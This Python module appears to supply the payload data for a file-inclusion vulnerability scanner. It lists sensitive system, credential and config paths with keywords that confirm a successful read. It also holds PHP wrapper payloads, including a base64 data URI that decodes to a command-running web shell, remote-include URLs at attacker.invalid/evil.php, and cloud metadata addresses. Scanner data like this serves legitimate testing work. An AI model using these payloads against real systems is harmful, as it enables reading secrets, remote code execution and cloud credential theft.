from __future__ import annotations

# ── Built-in sensitive paths ──────────────────────────────────
# (path, os_category, keyword, description)
PATHS = [
    # ── Linux ────────────────────────────────────────────────
    ("/etc/passwd",              "linux",   "root:x:",          "User accounts"),
    ("/etc/shadow",              "linux",   "$6$",              "Password hashes"),
    ("/etc/hosts",               "linux",   "127.0.0.1",        "Hosts file"),
    ("/etc/hostname",            "linux",   "",                 "Hostname"),
    ("/etc/issue",               "linux",   "",                 "OS banner"),
    ("/etc/os-release",          "linux",   "NAME=",            "OS release"),
    ("/etc/group",               "linux",   "root:",            "Groups"),
    ("/etc/fstab",               "linux",   "UUID=",            "Filesystem table"),
    ("/etc/crontab",             "linux",   "SHELL=",           "Cron jobs"),
    ("/etc/ssh/sshd_config",     "linux",   "Port ",            "SSH config"),
    ("/etc/mysql/my.cnf",        "linux",   "[mysqld]",         "MySQL config"),
    ("/etc/apache2/apache2.conf","linux",   "ServerRoot",       "Apache config"),
    ("/etc/nginx/nginx.conf",    "linux",   "worker_processes", "Nginx config"),
    ("/etc/php.ini",             "linux",   "allow_url_fopen",  "PHP config"),
    ("/etc/redis/redis.conf",    "linux",   "requirepass",      "Redis config"),
    ("/proc/self/environ",       "linux",   "HTTP_",            "Process env"),
    ("/proc/self/cmdline",       "linux",   "",                 "Process cmdline"),
    ("/proc/version",            "linux",   "Linux version",    "Kernel version"),
    ("/proc/net/tcp",            "linux",   "sl ",              "TCP connections"),
    ("/proc/self/fd/0",          "linux",   "",                 "STDIN fd"),
    ("/var/log/apache2/access.log","linux", "GET /",            "Apache access log"),
    ("/var/log/apache2/error.log", "linux", "[error]",          "Apache error log"),
    ("/var/log/nginx/access.log",  "linux", "GET /",            "Nginx access log"),
    ("/var/log/nginx/error.log",   "linux", "error",            "Nginx error log"),
    ("/var/log/auth.log",          "linux", "sshd",             "Auth log"),
    ("/var/log/syslog",            "linux", "systemd",          "Syslog"),
    ("/var/log/mail.log",          "linux", "postfix",          "Mail log"),
    ("/root/.bash_history",        "linux", "",                 "Root bash history"),
    ("/root/.ssh/id_rsa",          "linux", "BEGIN RSA",        "Root SSH key"),
    ("/root/.ssh/authorized_keys", "linux", "ssh-rsa",          "Root SSH auth keys"),
    ("/home/www-data/.ssh/id_rsa", "linux", "BEGIN RSA",        "www-data SSH key"),
    ("/var/www/html/index.php",    "linux", "<?php",            "Web root index"),
    ("/var/www/html/.env",         "linux", "DB_",              "Web .env"),
    ("/var/www/html/config.php",   "linux", "password",         "Web config.php"),
    # ── Windows ───────────────────────────────────────────────
    ("C:/Windows/win.ini",                         "windows","[fonts]",        "Windows ini"),
    ("C:/Windows/System32/drivers/etc/hosts",      "windows","127.0.0.1",      "Windows hosts"),
    ("C:/boot.ini",                                "windows","[boot loader]",  "Boot config"),
    ("C:/Windows/system.ini",                      "windows","[386Enh]",       "System ini"),
    ("C:/inetpub/wwwroot/web.config",              "windows","<configuration>","IIS web.config"),
    ("C:/xampp/apache/conf/httpd.conf",            "windows","DocumentRoot",   "XAMPP Apache"),
    ("C:/xampp/phpMyAdmin/config.inc.php",         "windows","blowfish_secret","phpMyAdmin cfg"),
    ("C:/xampp/mysql/bin/my.ini",                  "windows","[mysqld]",       "XAMPP MySQL"),
    ("C:/Windows/repair/sam",                      "windows","Administrator",  "SAM database"),
    ("C:/wamp/logs/apache_error.log",              "windows","[error]",        "WAMP error log"),
    # ── PHP / Web app ─────────────────────────────────────────
    ("../config.php",              "php",    "DB_",           "PHP config"),
    ("../../config.php",           "php",    "DB_",           "PHP config up2"),
    ("../wp-config.php",           "php",    "DB_PASSWORD",   "WordPress config"),
    ("../../wp-config.php",        "php",    "DB_PASSWORD",   "WordPress config up2"),
    ("../configuration.php",       "php",    "JConfig",       "Joomla config"),
    ("../../configuration.php",    "php",    "JConfig",       "Joomla config up2"),
    ("../config/database.php",     "php",    "password",      "Laravel DB config"),
    ("../app/config/database.php", "php",    "password",      "Symfony DB config"),
    ("../settings.py",             "python", "SECRET_KEY",    "Django settings"),
    ("../application.properties",  "java",   "datasource",    "Spring Boot props"),
    # ── Generic secrets ───────────────────────────────────────
    ("../.env",                    "generic","DB_PASSWORD",   ".env secrets"),
    ("../../.env",                 "generic","DB_PASSWORD",   ".env up2"),
    ("../../../.env",              "generic","DB_PASSWORD",   ".env up3"),
    ("../config.yml",              "generic","password:",     "YAML config"),
    ("../database.yml",            "generic","password:",     "DB config"),
    ("../config.json",             "generic","password",      "JSON config"),
    ("../.htpasswd",               "generic","$apr1$",        "htpasswd"),
    ("../.git/config",             "generic","[core]",        "Git config"),
    ("../.git/HEAD",               "generic","ref:",          "Git HEAD"),
]

# ── PHP Wrappers (expanded) ────────────────────────────────────
PHP_WRAPPERS = [
    ("php://filter/convert.base64-encode/resource=",
     "PHP filter base64"),
    ("php://filter/read=convert.base64-encode/resource=",
     "PHP filter read base64"),
    ("php://filter/convert.base64-encode/convert.base64-encode/resource=",
     "PHP filter double base64"),
    ("php://filter/read=string.rot13/resource=",
     "PHP filter rot13"),
    ("php://filter/zlib.deflate/convert.base64-encode/resource=",
     "PHP filter zlib+base64"),
    ("php://filter/read=string.toupper/resource=",
     "PHP filter toupper"),
    ("php://input",
     "PHP input stream (POST body)"),
    ("php://filter/convert.iconv.UTF-8.UTF-16/resource=",
     "PHP filter UTF-16 BOM"),
    ("data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
     "Data URI RCE probe"),
    ("data://text/plain,<?php phpinfo();?>",
     "Data URI phpinfo"),
    ("file:///",
     "File protocol"),
    ("expect://id",
     "Expect wrapper (RCE)"),
    ("zip://",
     "ZIP wrapper"),
    ("phar://",
     "PHAR wrapper"),
]

# Global fallback keywords
GLOBAL_KEYWORDS = [
    "root:x:", "root:!:", "$1$", "$6$",
    "[fonts]", "[boot loader]", "[386Enh]",
    "127.0.0.1", "DB_PASSWORD", "DB_HOST",
    "SECRET_KEY", "blowfish_secret",
    "BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY",
    "DocumentRoot", "ServerRoot",
    "worker_processes", "allow_url_fopen",
    "HTTP_HOST", "SERVER_SOFTWARE", "Linux version",
    "[core]", "ref: refs/", "datasource",
    "requirepass", "ssh-rsa",
]

# Safe RFI probes (no cloud metadata unless ALLOW_CLOUD_SSRF)
RFI_SAFE_URLS = [
    "https://example.com/",
    "http://127.0.0.1/",
    "http://localhost/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "//attacker.invalid/evil.php",
    "\\attacker.invalid\\share\\evil.php",
]

RFI_CLOUD_URLS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/",
    "http://169.254.169.254/",
]

# Back-compat alias
RFI_TEST_URLS = RFI_SAFE_URLS
